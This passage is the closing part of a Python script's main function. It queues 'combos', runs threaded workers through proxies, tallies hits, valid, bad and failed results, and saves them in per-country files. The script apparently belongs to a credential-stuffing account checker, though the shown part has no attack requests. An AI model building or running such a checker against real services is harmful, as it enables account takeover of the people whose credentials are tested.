    print(f"  {C_INFO}➜ threads:{C_END} {C_MAIN}{threads}{C_END}")
    print(f"  {C_INFO}➜ keyword:{C_END} {C_MAIN}{SEARCH_KEYWORD}{C_END}")
    print()
    print(f"{C_MAIN}{'═' * 70}{C_END}")
    print()

    q = queue.Queue()
    for c in combos:
        q.put(c)

    start_time = time.time()
    threading.Thread(target=progress_thread, daemon=True).start()

    ts = []
    for _ in range(threads):
        t = threading.Thread(target=worker, args=(q, proxies, keywords), daemon=True)
        t.start()
        ts.append(t)
    for t in ts:
        t.join()

    finalize_country_files()

    elapsed = time.time() - start_time
    print(f"\n\n{C_MAIN}{'═' * 70}{C_END}")
    print(f"  {C_HIT}✔ hits    {C_END}{C_WHITE}{hits_count}{C_END}")
    print(f"  {C_HIT}✔ valid   {C_END}{C_WHITE}{valid_count}{C_END}")
    print(f"  {C_ERR}✘ bad     {C_END}{C_WHITE}{bad_count}{C_END}")
    print(f"  {C_WARN}◇ fail    {C_END}{C_WHITE}{fail_count}{C_END}")
    print(f"  {C_INFO}chk     {C_END}{C_WHITE}{checked}{C_END}  {C_DIM}│{C_END}  {C_INFO}time{C_END} {C_WHITE}{elapsed:.1f}s{C_END}")
    print(f"  {C_DIM}📁 saved  {C_END}{C_INFO}{session_dir()}{C_END}")
    print(f"{C_MAIN}{'═' * 70}{C_END}")
    print_footer()
    input(f"\n  {C_DIM}press enter to exit...{C_END}")

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n  {C_WARN}exiting{C_END}")
        sys.exit(0)
